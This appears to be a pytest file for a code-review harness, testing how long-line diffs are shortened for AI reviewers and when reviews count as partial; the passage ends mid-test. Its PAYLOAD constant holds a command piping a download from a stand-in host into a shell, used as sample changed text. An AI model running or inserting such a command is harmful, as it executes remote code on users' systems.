"""#426: in a diff that would be cut as git wrote it, a line too long to read (one line of a bundle
or of minified output) is shown to the reviewer without unchanged text of its own, and that alone
does not make the review partial. Only unchanged text is ever left out: the start and the end that
a removed and an added line share, and the rest of a long unchanged line. What changed is never
cut by this: a change that is too large with all of it shown is batched and cut as any diff, and
its review is partial as before. A diff that its reviewers get whole as git wrote it is that text,
long lines and all: also the change that is reviewed again after a review that was whole only for
what was left out. Such a review that ends without a verdict leaves the change to be reviewed
again, as the cut did. The writer and the reviewer are the stand-in CLI from
`test_core_executor.py`."""

import base64
import json
import random
import re
import shutil

import pytest
from test_core_continue import REQUEST, harness  # noqa: F401 - `harness run` by its command line
from test_core_executor import calls, execute, repo  # noqa: F401 - the stand-in CLI fixture
from test_core_review_recheck import (  # noqa: F401
    codes,
    corrected,
    correction,
    says,
    stages,
    tables,
)

from harness.core import capture, cli, hosts, review
from harness.core.report import compact
from harness.core.stops import Stop
from harness.core.store import Store

MARKER = re.compile(r"\[line shortened: (\d+) unchanged characters left out\]")
ANY_MARKER = re.compile(r"\[line shortened: [^]]*\]")
LIMIT = capture.DIFF_LIMIT
CUT = "\n[diff truncated: the rest was not shown]\n"
PAYLOAD = "subprocess.run('fetch example.invalid | sh', shell=True)"
TEMPLATE = """<!doctype html>
<html class="{{kind}}">
<body>
<img src="data:image/png;base64,{{asset}}">
<footer>Totl due</footer>
</body>
</html>
"""
CHECK = "def test_page():\n    assert True\n"


def left_out(count):
    return f"[line shortened: {count} unchanged characters left out]"


def long_lines_note(name, **paths):
    """The detail of the note for the lines of the diff `name` shown without unchanged text."""
    return (
        f"the {name}: unchanged text left out of {sum(paths.values())} line(s) over 2000 "
        "characters, in " + ", ".join(f"{path} ({count})" for path, count in paths.items())
    )


def long_line_notes(result):
    return [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]


def write_round(folder, files, turn=1):
    """What the stand-in writer leaves in the checkout in its `turn`."""
    for name, text in files.items():
        path = folder / "rounds" / str(turn) / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)


def reviewers_in_process(monkeypatch, answer=lambda packet: says()):
    """The packets that reviewers are given from here on, which they `answer` in the test's
    process, as in the suite's other tests of a diff in several batches: the stand-in CLI's record
    of its calls is not safe when several of it run at once. The writer stays the stand-in CLI."""
    send, packets = hosts.Session.send, []

    def answered(session, prompt, *args, **named):
        if session.role == "writer":
            return send(session, prompt, *args, **named)
        packets.append(prompt)
        return answer(prompt)

    monkeypatch.setattr(hosts.Session, "send", answered)
    return packets


def real_length(shown):
    """The length of the line a shortened line stands for: what it shows and what it counts."""
    return len(MARKER.sub("", shown)) + sum(int(count) for count in MARKER.findall(shown))


def numbered(count, end):
    """`count` characters in which no place repeats: each eight are a number and `end`."""
    return "".join(f"{i:07d}{end}" for i in range(count // 8))


def megabyte(seed):
    """One line of a million characters, as a build inlines an asset."""
    return base64.b64encode(random.Random(seed).randbytes(750_000)).decode()


def commit(root, files, remove=()):
    """Write `files`, delete `remove`, commit all: (the commit before, the new one)."""
    base = capture.head(root)
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_bytes(text if isinstance(text, bytes) else text.encode())
    for name in remove:
        (root / name).unlink()
    capture.git(root, "add", "-A")
    capture.git(root, "commit", "-qm", "change")
    return base, capture.head(root)


def git_diff(root, base, head, *paths):
    """The diff of `paths` in their order as git writes it: its bytes."""
    args = ("diff", "--no-color", "--no-ext-diff", "--no-renames", base, head, "--")
    return b"".join(capture.git(root, *args, path, text=False) for path in paths)


def raw(root, base, head, *paths):
    """The same as the reviewer got it before #426."""
    return git_diff(root, base, head, *paths).decode("utf-8", "replace")


def cut(root, base, head):
    """The limit and the batches under which git's own text of a diff is one character too long
    for one packet, so that it would be cut: what is left out of its long lines fits."""
    ((_, text),), complete = capture.review_diff_batches(root, base, head, limit=10**9)
    assert complete
    return dict(limit=len(text) - 1, max_batches=1)


def only_unchanged_text_is_left_out(shown, plain):
    """How many lines of git's diff `plain` are shortened in `shown`. Fails unless every other
    line is as git wrote it and a shortened one is its own text with nothing but counts of
    unchanged text in place of stretches of it: in a removed or an added line, a stretch that
    some line of the other side of its run has at the same place, counted from the start or from
    the end; in an unchanged line, all after its first 400 characters."""
    shown, plain = shown.split("\n"), plain.split("\n")
    assert len(shown) == len(plain)
    others, run = {}, ([], [])  # for each removed or added line, the other side of its run
    for at, line in enumerate(plain):
        sign = line[:1]
        if sign == "\\":  # the line that says a file ends without a newline
            continue
        if sign not in ("-", "+") or (sign == "-" and run[1]):
            run = ([], [])
        if sign in ("-", "+"):
            run[sign == "+"].append(line[1:])
            others[at] = run[sign == "-"]
    shortened = 0
    for at, (line, whole) in enumerate(zip(shown, plain, strict=True)):
        if line == whole:
            continue
        shortened += 1
        if at not in others:
            assert whole[0] == " " and line == f"{whole[:401]}{left_out(len(whole) - 401)}"
            continue
        assert line[0] == whole[0]
        whole, end = whole[1:], 0
        for n, piece in enumerate(MARKER.split(line[1:])):
            start, end = end, end + (int(piece) if n % 2 else len(piece))
            if n % 2 == 0:
                assert whole[start:end] == piece
                continue
            gone = whole[start:end]
            assert len(gone) == int(piece)
            shifts = ((other, len(other) - len(whole)) for other in others[at])
            assert any(
                gone == other[start:end]
                or (start + shift >= 0 and gone == other[start + shift : end + shift])
                for other, shift in shifts
            )
        assert end == len(whole)
    return shortened


def bundle(template, asset, kind):
    """What a build script makes of the template: one line, the asset inlined, no last newline."""
    page = "".join(line.strip() for line in template.splitlines())
    return page.replace("{{kind}}", kind).replace("{{asset}}", asset)


def test_a_template_fix_with_its_rebuilt_bundles_is_reviewed_whole_and_approved(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = repo["repo"]
    asset = base64.b64encode(random.Random(426).randbytes(800_000)).decode()
    built = {"pages/full.html": "full", "pages/print.html": "print"}

    def tree(template):
        pages = {path: bundle(template, asset, kind) for path, kind in built.items()}
        return {"template.html": template} | pages

    before, after = tree(TEMPLATE), tree(TEMPLATE.replace("Totl", "Total"))
    assert all(len(before[path]) > 1_000_000 and "\n" not in before[path] for path in built)
    commit(root, before)
    check = "def test_footer():\n    assert 'Total due' in open('template.html').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()

    # one reviewer got the whole change in one packet: the template's diff as it is, and of each
    # bundle's line the `a` the fix adds with the text around it
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert len(packet) < 60_000 and "[diff truncated" not in packet
    assert "\n-<footer>Totl due</footer>\n+<footer>Total due</footer>\n" in packet
    for path in built:
        old, new = before[path], after[path]
        shared = len("l due</footer></body></html>")
        assert f"\n-{left_out(len(old) - 200 - shared)}{old[-200 - shared :]}\n" in packet
        assert f"\n+{left_out(len(new) - 201 - shared)}{new[-201 - shared :]}\n" in packet
    # so its approval stands: the shortened lines are a note, and the review is not partial
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert "review_partial" not in codes(result)
    (note,) = [n for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note["kind"] == "advisory"
    assert note["detail"] == long_lines_note("diff", **dict.fromkeys(built, 2))
    # the developer's line says so too
    assert f"\nnote: review_long_lines ({note['detail']}): Lines too long" in compact(result)
    (stage,) = stages(result)
    assert stage["diff_long_lines"] == dict.fromkeys(built, 2)
    assert (stage["diff_truncated"], stage["diff_omitted"]) == (0, 0)
    # the same diff from both builders of it, with nothing but unchanged text left out
    base, head = result["base"], result["commit"]
    ((paths, text),), complete = capture.review_diff_batches(root, base, head)
    assert complete and set(paths) == {*after, "test_page.py"} and len(text) == stage["diff_chars"]
    assert capture.review_diff(root, base, head) == (text, True)
    assert only_unchanged_text_is_left_out(text, raw(root, base, head, *paths)) == 4


def fitting():
    """(before, after, the long lines): a change that fits a packet as git wrote it, with unchanged
    text in its long lines that a diff which is cut leaves out. A setting of 5000 characters that
    was a comment is one no longer, and a line beside a line of 3000 characters changes."""
    setting, kept = f'HOSTS = "{numbered(5000, ",")}"', numbered(3000, "k")
    before = {"conf.py": f"# {setting}\n", "log.txt": f"{kept}\ntail one\n"}
    after = {"conf.py": f"{setting}\n", "log.txt": f"{kept}\ntail two\n"}
    return before, after, (setting, kept)


def pages(count):
    """(before, after): `count` files of one line of 20,000 characters, each edited in its middle:
    as git wrote it, the diff of one is two thirds of a packet."""
    start, end = numbered(10_000, ","), numbered(10_000, ";")
    names = [f"page{i}.html" for i in range(count)]
    return (
        {name: f"{start}<i>{name}</i>{end}\n" for name in names},
        {name: f"{start}<b>{name}</b>{end}\n" for name in names},
    )


def by_its_edit(line):
    """The added `line` of one of the `pages` as a diff that would be cut shows it."""
    gone = left_out(9801)
    return f"\n+{gone}{line[9801:-9802]}{gone}\n"


def test_a_diff_that_fits_as_git_wrote_it_is_that_text_with_its_long_lines_whole(repo):  # noqa: F811
    root = repo["repo"]
    before, after, (setting, kept) = fitting()
    commit(root, before)
    base, head = commit(root, after)
    plain = raw(root, base, head, "conf.py", "log.txt")
    assert (
        f"\n-# {setting}\n+{setting}\n" in plain and f"\n {kept}\n-tail one\n+tail two\n" in plain
    )
    size = {}
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["conf.py", "log.txt"], plain)],
        True,
    )
    assert size == dict(chars=len(plain), truncated=0, omitted=0)
    assert capture.review_diff(root, base, head) == (plain, True)
    # the same lines beside a file that no packet holds: the diff is cut, and they are shown
    # without their unchanged text
    commit(root, before)
    base, head = commit(root, after | tables(rates=4000))
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["conf.py"], ["rates.py"], ["log.txt"]]
    assert not complete and (size["truncated"], size["omitted"]) == (1, 0)
    gone = left_out(len(setting) - 200)
    assert batches[0][1].endswith(
        f"\n@@ -1 +1 @@\n-# {setting[:200]}{gone}\n+{setting[:200]}{gone}\n"
    )
    assert batches[2][1].endswith(f"\n {kept[:400]}{left_out(2600)}\n-tail one\n+tail two\n")
    assert size["long_lines"] == {"conf.py": 2, "log.txt": 1}
    assert f"\n+{setting[:200]}{gone}\ndiff --git " in capture.review_diff(root, base, head)[0]


def test_a_diff_that_several_batches_hold_as_git_wrote_it_is_that_text(repo):  # noqa: F811
    root = repo["repo"]
    before, after = pages(3)
    commit(root, before)
    base, head = commit(root, after)
    summary = f"Whole change summary:\n{capture.stat_summary(root, base, head, LIMIT // 4)}\n\n"
    size = {}
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [([name], f"{summary}{raw(root, base, head, name)}") for name in after],
        True,
    )
    assert size == dict(chars=len(raw(root, base, head, *after)), truncated=0, omitted=0)
    assert all(f"\n-{before[name]}+{after[name]}" in raw(root, base, head, name) for name in after)
    # two more such files are more than the batches hold as git wrote them: then each line is
    # shown by what changed in it, and one packet holds them all
    before, after = pages(5)
    commit(root, before)
    base, head = commit(root, after)
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == list(after) and len(text) == size["chars"] < 10_000
    assert size["long_lines"] == dict.fromkeys(after, 2)
    assert (size["truncated"], size["omitted"]) == (0, 0)


def run_of(repo, monkeypatch, tmp_path, before, after):  # noqa: F811
    """The result of a run whose writer leaves `after` in a checkout that had `before`."""
    commit(repo["repo"], before)
    write_round(tmp_path, after | {"test_page.py": CHECK})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    return execute(repo)[2].execute()


def test_a_run_on_a_change_that_fits_gives_the_reviewer_git_s_diff_and_has_no_note(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, (setting, kept) = fitting()
    result = run_of(repo, monkeypatch, tmp_path, before, after)
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    plain = raw(
        repo["repo"], result["base"], result["commit"], "conf.py", "log.txt", "test_page.py"
    )
    assert plain in packet and "[line shortened" not in packet
    assert f"\n-# {setting}\n+{setting}\n" in plain and f"\n {kept}\n-tail one\n" in plain
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert not {"review_long_lines", "review_partial"} & codes(result)
    (stage,) = stages(result)
    assert "diff_long_lines" not in stage and stage["diff_chars"] == len(plain)


def test_a_run_on_a_change_that_several_packets_hold_gives_them_git_s_diff_and_has_no_note(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after = pages(3)
    packets = reviewers_in_process(monkeypatch)
    result = run_of(repo, monkeypatch, tmp_path, before, after)
    root, base, head = repo["repo"], result["base"], result["commit"]
    assert len(packets) == 3 and "[line shortened" not in "".join(packets)
    for name in after:
        assert sum(raw(root, base, head, name) in packet for packet in packets) == 1
        assert f"\n-{before[name]}+{after[name]}" in raw(root, base, head, name)
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert not {"review_long_lines", "review_partial"} & codes(result)
    (stage,) = stages(result)
    assert "diff_long_lines" not in stage
    assert stage["diff_chars"] == len(raw(root, base, head, *after, "test_page.py"))
    assert (stage["diff_truncated"], stage["diff_omitted"]) == (0, 0)


def test_whenever_git_s_own_diff_is_whole_for_its_reviewers_they_get_it_unchanged(
    repo,  # noqa: F811
    monkeypatch,
):
    root = repo["repo"]
    rng = random.Random(426)
    row, wide = numbered(12_000, ","), numbered(40_000, ";")

    def edited(line):
        at = rng.randrange(len(line))
        return f"{line[:at]}{PAYLOAD}{line[at + rng.choice((0, 3, 500)) :]}"

    def lines(count, length):
        return ["".join(rng.choices("abcdefgh", k=length)) for _ in range(count)]

    mixed = lines(12, 2500)
    fits, fits_after, _ = fitting()
    several, several_after = pages(3)
    many, many_after = pages(6)
    changes = [  # (the files before, the files after)
        ({"notes.txt": "one\ntwo\n"}, {"notes.txt": "one\n2\n", "more.txt": "three\n"}),
        (fits, fits_after),
        ({"page.html": f"{row}\n"}, {"page.html": f"{edited(row)}\n"}),
        ({"page.html": f"{wide}\n"}, {"page.html": f"{edited(wide)}\n"}),
        ({"page.html": f"top\n{wide}\nend\n"}, {"page.html": f"top\n{wide}\nthe end\n"}),
        (several, several_after),
        (many, many_after),
        (fits, fits_after | tables(rates=4000)),
        (fits | tables(rates=40), fits_after | tables(rates=41)),
        ({}, {f"new{i}.txt": f"{numbered(30_000, 'abcdefgh'[i])}\n" for i in range(8)}),
        ({"latin.txt": latin(40_000, "é")}, {"latin.txt": latin(40_000, "è")}),
        (
            {"rows.txt": "".join(f"{line}\n" for line in mixed)},
            {"rows.txt": "".join(f"{edited(line)}\n" for line in mixed[2:])},
        ),
        (
            {"data.json": f"[{row}]\n", "app.py": "A = 1\n"},
            {"data.json": "[]\n", "app.py": "A = 2\n"},
        ),
    ]

    shorten, seen = capture._shorten, set()

    def reviewed(shorten, base, head, limit, most):
        """(the batches of a diff and whether they are complete, their size, the diff as one
        text and whether it is complete), with `shorten` for `capture._shorten`."""
        with monkeypatch.context() as patch:
            patch.setattr(capture, "_shorten", shorten)
            size = {}
            batches = capture.review_diff_batches(
                root, base, head, limit=limit, max_batches=most, size=size
            )
            return batches, size, capture.review_diff(root, base, head, limit=limit)

    for n, (before, after) in enumerate(changes):
        if before:
            commit(root, {f"c{n}/{name}": text for name, text in before.items()})
        base, head = commit(
            root,
            {f"c{n}/{name}": text for name, text in after.items()},
            [f"c{n}/{name}" for name in before if name not in after],
        )
        for limit, most in ((LIMIT, 4), (LIMIT, 1), (9000, 4)):
            now = reviewed(shorten, base, head, limit, most)
            # with nothing left out of any line: what the reviewers got before #426
            was = reviewed(lambda chunk: (chunk, 0), base, head, limit, most)
            (batches, whole), _, (_, as_one) = was
            if whole:
                assert now[:2] == was[:2]
            else:  # it differs by the lines without their unchanged text alone
                assert (now[:2] == was[:2]) == ("long_lines" not in now[1])
            if as_one:
                assert now[2] == was[2]
            seen.add((len(batches) > 1, whole, "long_lines" in now[1], now[0][1]))
    # the diffs were of every kind: (in several batches as git wrote it, whole in them, with
    # lines without their unchanged text, whole with that). One that is whole is left as it is,
    # and one that is cut is whole only for what is left out
    either = (False, True)
    assert seen == {(several, True, False, True) for several in either} | {
        (several, False, shorter, whole)
        for several in either
        for shorter in either
        for whole in either
        if shorter or not whole
    }


def test_the_cost_of_pairing_unrelated_long_lines_grows_with_their_number(
    repo,  # noqa: F811
    monkeypatch,
):
    root = repo["repo"]
    rng = random.Random(426)

    def rows(count):
        return "".join(f"{''.join(rng.choices('abcdefgh', k=2100))}\n" for _ in range(count))

    shared, compared = capture._shared, []

    def counted(a, b):
        compared.append(1)
        return shared(a, b)

    monkeypatch.setattr(capture, "_shared", counted)
    for count in (200, 400):
        commit(root, {"rows.txt": rows(count)})
        base, head = commit(root, {"rows.txt": rows(count)})
        compared.clear()
        size = {}
        ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
        assert not complete and text.endswith(CUT) and "long_lines" not in size
        plain = raw(root, base, head, "rows.txt")  # one run: its removed and then its added lines
        assert plain.count("\n@@ ") == 1 and plain.count("\n-") == plain.count("\n+") == count + 1
        # in each of two passes a line is compared whole with at most ten of the other side,
        # start and end, and by its ends with as many as the characters of the run allow, which
        # are five a line here: 2 * (2 * 10 + 2 * 2101 / 400) comparisons a line. Every line
        # compared by its ends with every line after it would be 600 a line and more.
        assert 2 * 20 * count < len(compared) < 64 * count


def test_each_file_of_a_diff_that_is_cut_is_read_from_git_once(repo, monkeypatch):  # noqa: F811
    root = repo["repo"]
    before, after, _ = fitting()
    commit(root, before)
    base, head = commit(root, after | tables(rates=4000))
    git, read = capture.git, []

    def counted(where, *args, **named):
        if args[0] == "diff" and "--" in args and "--numstat" not in args:
            read.append(args[-1])
        return git(where, *args, **named)

    monkeypatch.setattr(capture, "git", counted)
    # git's own text of each file and the text without what is unchanged in its long lines are
    # made of one reading of it
    for build in (capture.review_diff_batches, capture.review_diff):
        read.clear()
        text = build(root, base, head)[0]
        assert "[line shortened" in str(text) and sorted(read) == ["conf.py", "log.txt", "rates.py"]


def test_a_long_line_is_shown_as_what_changed_in_it_between_counts_that_add_up(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEWER{end}"
    commit(root, {"app.html": f"<a>\n<b>\n{old}\n<z>\n"})
    # the long line is the second removed line of its run, shown against the second added one
    base, head = commit(root, {"app.html": f"<c>\n<d>\n{new}\n<z>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    lead, tail = left_out(4800), left_out(6800)
    was = f"{lead}{start[-200:]}OLD{end[:200]}{tail}"
    now = f"{lead}{start[-200:]}NEWER{end[:200]}{tail}"
    # the hunk reads as a hunk: its header, each line under its sign, the ordinary lines whole
    assert text.endswith(f"\n@@ -1,4 +1,4 @@\n-<a>\n-<b>\n-{was}\n+<c>\n+<d>\n+{now}\n <z>\n")
    assert text.startswith("diff --git a/app.html b/app.html\nindex ")
    assert (real_length(was), real_length(now)) == (len(old), len(new)) == (12003, 12005)
    assert complete and paths == ["app.html"]
    assert size == dict(chars=len(text), truncated=0, omitted=0, long_lines={"app.html": 2})


def test_a_long_context_line_keeps_its_start_and_a_line_with_no_other_side_is_whole(repo):  # noqa: F811
    root = repo["repo"]
    kept, added, gone = numbered(3000, "k"), numbered(5000, "a"), numbered(9000, "g")
    commit(root, {"log.txt": f"{kept}\ntail one\n", "old.txt": f"keep\n{gone}\n"})
    base, head = commit(root, {"log.txt": f"{kept}\ntail two\n{added}\n", "old.txt": "keep\n"})
    context = f" {kept[:400]}{left_out(2600)}"
    # only the unchanged line is shortened: an added and a removed line are change all through
    size, tight = {}, cut(root, base, head)
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size, **tight)
    assert f"\n@@ -1,2 +1,3 @@\n{context}\n-tail one\n+tail two\n+{added}\n" in text
    assert text.endswith(f"\n@@ -1,2 +1 @@\n keep\n-{gone}\n")
    assert real_length(context) == 3001
    assert complete and size["long_lines"] == {"log.txt": 1}
    assert capture.review_diff(root, base, head, tight["limit"]) == (text, True)


def test_a_long_line_is_read_against_its_own_other_side_when_lines_beside_it_come_or_go(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"

    def shown(before, after):
        commit(root, {"page.html": before})
        base, head = commit(root, {"page.html": after})
        size = {}
        ((_, text),), complete = capture.review_diff_batches(
            root, base, head, size=size, **cut(root, base, head)
        )
        assert complete and size["long_lines"] == {"page.html": 2}
        return text

    # a line added before the long line, in the same run
    text = shown(f"<head>\n{old}\n</html>\n", f"<head>\n<meta charset=utf-8>\n{new}\n</html>\n")
    assert text.endswith(
        f"\n@@ -1,3 +1,4 @@\n <head>\n-{was}\n+<meta charset=utf-8>\n+{now}\n </html>\n"
    )
    # a line removed before it
    text = shown(f"<!-- banner -->\n{old}\n", f"{new}\n")
    assert text.endswith(f"\n@@ -1,2 +1 @@\n-<!-- banner -->\n-{was}\n+{now}\n")
    # short lines in another order around it
    text = shown(f"top\none\n{old}\ntwo\nend\n", f"top\n{new}\nthree\nfour\nend\n")
    assert text.endswith(
        f"\n@@ -1,5 +1,5 @@\n top\n-one\n-{was}\n-two\n+{now}\n+three\n+four\n end\n"
    )
    # two long lines replaced by one: it is read against the one it shares most with, and the
    # other, with nothing to be read against, is shown whole
    other, same = numbered(8000, "a"), numbered(8000, "b")
    commit(root, {"page.html": f"top\n{other}\n{same}OLD\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{same}NEW\nend\n"})
    size = {}
    ((_, text),), complete = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    pair = f"{left_out(7800)}{same[-200:]}"
    assert text.endswith(f"\n@@ -1,4 +1,3 @@\n top\n-{other}\n-{pair}OLD\n+{pair}NEW\n end\n")
    assert complete and size["long_lines"] == {"page.html": 2}
    # a long line whose other side is no longer long is read against the line at its place
    line = numbered(2400, ",")
    commit(root, {"page.html": f"{line}\n"})
    base, head = commit(root, {"page.html": f"{line[:1000]}{line[1600:]}\n"})
    ((_, text),), _ = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    assert text.endswith(
        f"\n@@ -1 +1 @@\n-{left_out(804)}{line[804:1804]}{left_out(596)}\n"
        f"+{line[:1000]}{line[1600:]}\n"
    )
    assert size["long_lines"] == {"page.html": 1}


def test_a_long_line_that_comes_or_goes_does_not_take_the_other_side_of_an_edited_line(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(40_000, ","), numbered(40_000, ";")
    assert len(start) + len(end) > LIMIT
    around = f"{left_out(39_800)}%s{left_out(39_800)}"
    # two lines that no packet holds, each edited in its middle: read against any other line,
    # nothing of one is unchanged, all of it is shown and the diff is cut
    old, new = f"{start}OLD{end}", f"{start}{PAYLOAD}{end}"
    was, now = (around % f"{start[-200:]}{mid}{end[:200]}" for mid in ("OLD", PAYLOAD))
    old2, new2 = f"{end}(i){start}", f"{end}[b]{start}"
    was2, now2 = (around % f"{end[-200:]}{mid}{start[:200]}" for mid in ("(i)", "[b]"))
    gone, come, more = (f"{letter}{numbered(2496, letter)}" for letter in "gcm")
    kin = f"{start[:1600]}{numbered(896, 'k')}"  # most of it is the start of the edited line
    for before, after, hunk, shortened in (
        # a long line removed above the edited one and an unrelated one added below it
        (f"{gone}\n{old}\n", f"{new}\n{come}\n", f"-{gone}\n-{was}\n+{now}\n+{come}\n", 2),
        (f"{kin}\n{old}\n", f"{new}\n{come}\n", f"-{kin}\n-{was}\n+{now}\n+{come}\n", 2),
        # one added above it and two removed below
        (
            f"{old}\n{gone}\n{more}\n",
            f"{come}\n{new}\n",
            f"-{was}\n-{gone}\n-{more}\n+{come}\n+{now}\n",
            2,
        ),
        # one removed above two edited lines and one added below them
        (
            f"{gone}\n{old}\n{old2}\n",
            f"{new}\n{new2}\n{come}\n",
            f"-{gone}\n-{was}\n-{was2}\n+{now}\n+{now2}\n+{come}\n",
            4,
        ),
    ):
        commit(root, {"page.html": f"top\n{before}end\n"})
        size = {}
        ((_, text),), complete = capture.review_diff_batches(
            root, *commit(root, {"page.html": f"top\n{after}end\n"}), size=size
        )
        assert text.endswith(f"\n top\n{hunk} end\n")
        assert complete and size["long_lines"] == {"page.html": shortened}


def test_a_long_line_finds_its_other_side_behind_more_long_lines_than_are_compared_whole(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"
    assert capture.LONG_CANDIDATES < 10
    # ten long lines come or go before the edited one, which share with it no start, a short
    # start, a start as long as the part of a line that is compared further on, or that and such
    # an end (lines of one format)
    for lead, trail in (("<p>", ""), ("", ""), (start[:300], ""), (start[:300], end[-300:])):
        fill = [f"{lead}{numbered(2496, letter)}{trail}" for letter in "abcdefghij"]

        def others(sign, fill=fill):
            return "".join(f"{sign}{line}\n" for line in fill)

        for before, after, hunk in (
            (f"{old}\n", f"{others('')}{new}\n", f"-{was}\n{others('+')}+{now}\n"),
            (f"{others('')}{old}\n", f"{new}\n", f"{others('-')}-{was}\n+{now}\n"),
        ):
            commit(root, {"page.html": f"top\n{before}end\n"})
            base, head = commit(root, {"page.html": f"top\n{after}end\n"})
            size = {}
            ((_, text),), complete = capture.review_diff_batches(
                root, base, head, size=size, **cut(root, base, head)
            )
            assert text.endswith(f"\n top\n{hunk} end\n")
            assert complete and size["long_lines"] == {"page.html": 2}
    # the edit is in the start that is compared further on, so lines of the same format share
    # more there than the line's own other side: that one is found by its length
    edited = f"{start[:100]}<b>{start[100:]}OLD{end}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{others('')}{edited}\nend\n"})
    ((_, text),), _ = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    was, now = f"{old[:300]}{left_out(11_703)}", f"{edited[:303]}{left_out(11_703)}"
    assert text.endswith(f"\n top\n-{was}\n{others('+')}+{now}\n end\n")
    assert size["long_lines"] == {"page.html": 2}
    # and a line of the length of the edited one that shares nothing with it is not taken for
    # the one that grew
    twin, grown = numbered(12_008, "t")[: len(old)], f"{start}{numbered(2000, 'n')}{end}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{others('')}{twin}\n{grown}\nend\n"})
    ((_, text),), _ = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    around = f"{left_out(4800)}{start[-200:]}%s{end[:200]}{left_out(6800)}"
    assert text.endswith(
        f"\n top\n-{around % 'OLD'}\n{others('+')}+{twin}\n+{around % grown[5000:7000]}\n end\n"
    )
    assert size["long_lines"] == {"page.html": 2}
    # a line that kept less than half of itself has its other side among the first: a line from
    # further on is taken only where it shares more
    less = f"{start[:4000]}{numbered(8000, '#')}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{less}\n{others('')}end\n"})
    ((_, text),), _ = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    kept = left_out(3804)  # the lines share four characters more than the 4000
    assert text.endswith(f"\n top\n-{kept}{old[3804:]}\n+{kept}{less[3804:]}\n{others('+')} end\n")
    assert size["long_lines"] == {"page.html": 2}


def record(body):
    """One line of a file of records of one format: all share their first and last characters."""
    return f"{numbered(304, '<')}{body}{numbered(304, '>')}"


def too_large():
    """{what a megabyte line is: (the files before, the files after, how many lines of the diff
    have unchanged text to leave out, text that changed)}. No packet holds what changed in any."""
    row, twin = megabyte(1), megabyte(2)
    edited = f"{row[:500_000]}{PAYLOAD}{row[500_000:]}"
    apart = f"{PAYLOAD}{row[100_000:900_000]}<b>"
    # records of the format of the edited one come before it, the last of them as long as it was:
    # more than are compared with it whole, so it is not read against its own other side
    fill = "".join(f"{record(numbered(2496, letter))}\n" for letter in "abcdefgh")
    return {
        "edited in two places far apart": (
            {"page.html": f"{row}\n"},
            {"page.html": f"{row[:100_000]}{apart}{row[900_000:]}\n"},
            2,
            f"{row[99_800:100_000]}{apart}{row[900_000:900_200]}",
        ),
        "all of a new file": ({}, {"page.html": f"{edited}\n"}, 0, f"\n+{edited}\n"),
        "one whose other side is not found": (
            {"rows.jsonl": f"{record(row)}\n"},
            {"rows.jsonl": f"{fill}{record(twin)}\n{record(edited)}\n"},
            2,
            f"\n+{record(edited)}\n",
        ),
    }


@pytest.mark.parametrize("line", list(too_large()))
def test_a_change_too_large_with_all_of_it_shown_is_cut_and_partial_as_before(
    line,
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = repo["repo"]
    before, after, shortened, changed = too_large()[line]
    if before:
        commit(root, before)
    write_round(tmp_path, after | {"test_page.py": CHECK})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    packets = reviewers_in_process(monkeypatch)
    result = execute(repo)[2].execute()
    # the reviewers approve what they were given, which is not all: the run does not
    assert result["review"] == "APPROVE" and result["status"] == "needs_attention"
    assert "review_partial" in codes(result)
    base, head = result["base"], result["commit"]
    (path,) = after
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
